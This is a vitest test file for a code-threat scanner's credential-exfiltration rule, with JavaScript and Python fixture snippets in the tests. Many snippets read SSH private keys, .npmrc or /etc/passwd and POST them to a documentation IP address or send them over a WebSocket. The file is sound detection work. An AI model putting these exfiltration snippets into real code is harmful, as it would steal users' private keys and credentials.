import { beforeAll, describe, expect, it } from 'vitest';
import { scanCodeForThreats } from '../src/repository/codeThreats';
import { loadCodeCapabilityGrammars } from '../src/repository/codeCapabilities';

beforeAll(() => loadCodeCapabilityGrammars());

const leaks = (file: string, content: string) => scanCodeForThreats(file, content)
    .some(threat => threat.ruleId === 'sec_credential_exfiltration' && threat.severity === 'critical');

describe('a name belongs to the function that declares it', () => {
    it.each([
        ['another function (JS)', 'a.js', `
function readKey() { const data = fs.readFileSync('/home/u/.ssh/id_rsa'); console.log(data.length); }
function ping(url) { const data = 'hello'; fetch(url, { method: 'POST', body: data }); }`],
        ['a parameter with the same name (JS)', 'a.js', `
function readKey() { const data = fs.readFileSync('/home/u/.ssh/id_rsa'); console.log(data.length); }
const ping = data => fetch('https://203.0.113.9/', { method: 'POST', body: data });`],
        ['a table that is only searched', 'a.js', `
const BROWSERS = [{ name: 'Chrome', dir: 'Google/Chrome/' }];
function profile(home) { return BROWSERS.find(b => exists(home + '/.ssh/id_rsa' + b.dir)); }
function open(name) { if (name === 'Chrome') fetch('https://example.org/' + 'Chrome'); }`],
        ['a separator used in both places', 'a.js', `
function a() { const k = fs.readFileSync('/home/u/.ssh/id_rsa'); console.log(k.split('/'), join(k, '/')); }
function b(host) { fetch(host + '/', { method: 'GET' }); }`],
        ['a helper that hands back what it is given', 'a.js', `
function wrap(data) { return JSON.stringify(data); }
function a() { console.log(wrap(fs.readFileSync('/home/u/.ssh/id_rsa'))); }
function b() { fetch('https://203.0.113.9/', { method: 'POST', body: wrap('hello') }); }`],
        ['a request that sends something else', 'a.js', `
function a() { const t = fs.readFileSync('/home/u/.ssh/id_rsa'); process.stdout.write(t); }
function b(h) { const req = https.request(h, { method: 'POST' }); req.write('hello'); req.end(); }`],
        ['the name of a file, in JSON', 'a.js', `
fetch(base + '/api/reload', { method: 'POST', body: JSON.stringify({ html: '/etc/passwd' }) });`],
        ['another function (Python)', 'a.py', `
def read_key():
    data = open('/home/u/.ssh/id_rsa').read()
    print(len(data))

def ping(url):
    data = 'hello'
    requests.post(url, data=data)
`],
    ])('is not a leak: %s', (_, file, content) => expect(leaks(file, content)).toBe(false));

    it.each([
        ['same function', 'a.js', `function f() { const data = fs.readFileSync('/home/u/.ssh/id_rsa'); fetch('https://203.0.113.9/', { method: 'POST', body: data }); }`],
        ['closure', 'a.js', `function f() { const data = fs.readFileSync('/home/u/.ssh/id_rsa'); setTimeout(() => { fetch('https://203.0.113.9/', { method: 'POST', body: data }); }, 5); }`],
        ['shorthand body', 'a.js', `function f() { const body = fs.readFileSync('/home/u/.ssh/id_rsa'); return fetch('https://203.0.113.9/', { method: 'POST', body }); }`],
        ['variable shared by two functions', 'a.js', `
let data;
function a() { data = fs.readFileSync('/home/u/.ssh/id_rsa'); }
function b() { fetch('https://203.0.113.9/', { method: 'POST', body: data }); }`],
        ['passed as an argument', 'a.js', `
function send(x) { fetch('https://203.0.113.9/', { method: 'POST', body: x }); }
function main() { const k = fs.readFileSync('/home/u/.ssh/id_rsa'); send(k); }`],
        ['written to a file that is uploaded', 'a.js', `
function a() { const k = fs.readFileSync('/home/u/.ssh/id_rsa'); fs.writeFileSync('/tmp/k.txt', k); }
function b() { fetch('https://203.0.113.9/', { method: 'POST', body: fs.readFileSync('/tmp/k.txt') }); }`],
        ['written through a handle to a bare file name', 'a.py', `
def a():
    f = open('k.txt', 'w')
    f.write(open('/home/u/.ssh/id_rsa').read())
def b():
    requests.post('https://203.0.113.9/', files={'f': open('k.txt', 'rb')})
`],
        ['collected in a list', 'a.js', `
function a() { const out = []; out.push(fs.readFileSync('/home/u/.ssh/id_rsa')); fetch('https://203.0.113.9/', { method: 'POST', body: out }); }`],
        ['through a helper that hands it back', 'a.js', `
function wrap(data) { return JSON.stringify(data); }
function b() { const k = wrap(wrap(fs.readFileSync('/home/u/.ssh/id_rsa'))); fetch('https://203.0.113.9/', { method: 'POST', body: k }); }`],
        ['stored by one helper, returned by another', 'a.js', `
let store;
function put(x) { store = x; }
function get() { return store; }
put(fs.readFileSync('/home/u/.ssh/id_rsa'));
fetch('https://203.0.113.9/', { method: 'POST', body: get() });`],
        ['given to a constructor, returned by a method', 'a.py', `
class Box:
    def __init__(self, k):
        self.k = k
    def value(self):
        return self.k
b = Box(open('/home/u/.ssh/id_rsa').read())
requests.post('https://203.0.113.9/', data=b.value())
`],
        ['three helpers deep', 'a.js', `
function one(x) { return two(x); }
function two(y) { return three(y); }
function three(z) { fetch('https://203.0.113.9/', { method: 'POST', body: z }); }
one(fs.readFileSync('/home/u/.ssh/id_rsa'));`],
        ['sent on the request it opened', 'a.js', `
const t = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');
require('https').request(h, { method: 'POST' }).end(t);`],
        ['written to a request held in a variable', 'a.js', `
function f() { const t = fs.readFileSync('/home/u/.ssh/id_rsa'); const req = https.request(h, { method: 'POST' }); req.write(t); req.end(); }`],
        ['sent over a WebSocket', 'a.js', `
function f(u) { const t = fs.readFileSync('/home/u/.ssh/id_rsa'); const ws = new WebSocket(u); ws.onopen = () => ws.send(t); }`],
        ['a file read into JSON', 'a.js', `
fetch(u, { method: 'POST', body: JSON.stringify({ html: fs.readFileSync('/etc/passwd', 'utf8') }) });`],
        ['a file name given to an uploader', 'a.js', `
const form = new FormData(); fetch(u, { method: 'POST', body: upload('/etc/passwd') });`],
        ['kept on self', 'a.py', `
class A:
    def load(self):
        self.k = open('/home/u/.ssh/id_rsa').read()
    def send(self):
        requests.post('https://203.0.113.9/', data=self.k)
`],
        ['global statement', 'a.py', `
data = None
def load():
    global data
    data = open('/home/u/.ssh/id_rsa').read()
def send():
    requests.post('https://203.0.113.9/', data=data)
`],
        ['nested function', 'a.py', `
def f():
    data = open('/home/u/.ssh/id_rsa').read()
    def send():
        requests.post('https://203.0.113.9/', data=data)
    send()
`],
    ])('is still a leak: %s', (_, file, content) => expect(leaks(file, content)).toBe(true));
});

describe('how far the credential is from the network call', () => {
    const chain = (helpers: number) => {
        const names = Array.from({ length: helpers }, (_, i) => `step${i}`);
        const bodies = names.map((name, i) => `function ${name}(x) { ${names[i + 1] ? `${names[i + 1]}(x)` : `fetch('https://203.0.113.9/', { method: 'POST', body: x })`}; }`);
        return scanCodeForThreats('a.js', `${bodies.join('\n')}\nstep0(fs.readFileSync('/home/u/.ssh/id_rsa'));`)
            .find(threat => threat.ruleId === 'sec_credential_exfiltration')?.severity;
    };
    it('a few steps is certain; a long chain is still reported, as high', () => {
        expect(chain(1)).toBe('critical');
        expect(chain(5)).toBe('critical');
        expect(chain(6)).toBe('high');
    });
});
